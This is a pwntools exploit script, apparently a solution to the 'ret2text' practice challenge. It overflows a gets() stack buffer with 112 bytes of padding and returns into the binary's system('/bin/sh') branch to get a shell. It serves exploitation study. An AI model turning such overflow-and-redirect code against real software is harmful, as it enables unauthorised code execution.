#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""ret2text：main 用 gets 读入 100 字节栈缓冲区，溢出返回地址跳入 secure() 的
system("/bin/sh") 分支（0x804863a），从而绕过 rand() 对比。

偏移：buf 起点 = esp+0x1c，对齐后的栈帧使 buf 到 ebp+4 共 0x70 字节。
"""
import os
import sys

from pwn import ELF, context, log, p32

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)),
                                "..", "..", "common"))
from exp_common import start, verify_shell  # noqa: E402

TARGET = 0x804863A   # secure() 中 mov [esp], "/bin/sh"; call system@plt
OFFSET = 0x70        # 112 字节到返回地址


def main():
    context.log_level = "info"
    elf = ELF("./bin/ret2text", checksec=False)
    log.info("main=%#x secure=%#x target=%#x", elf.symbols["main"],
             elf.symbols["secure"], TARGET)

    p = start("ret2text", "ret2text")
    payload = b"A" * OFFSET + p32(TARGET)
    p.sendline(payload)
    ok = verify_shell(p, "PWNED_ret2text")
    log.success("ret2text %s", "成功" if ok else "失败")
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())
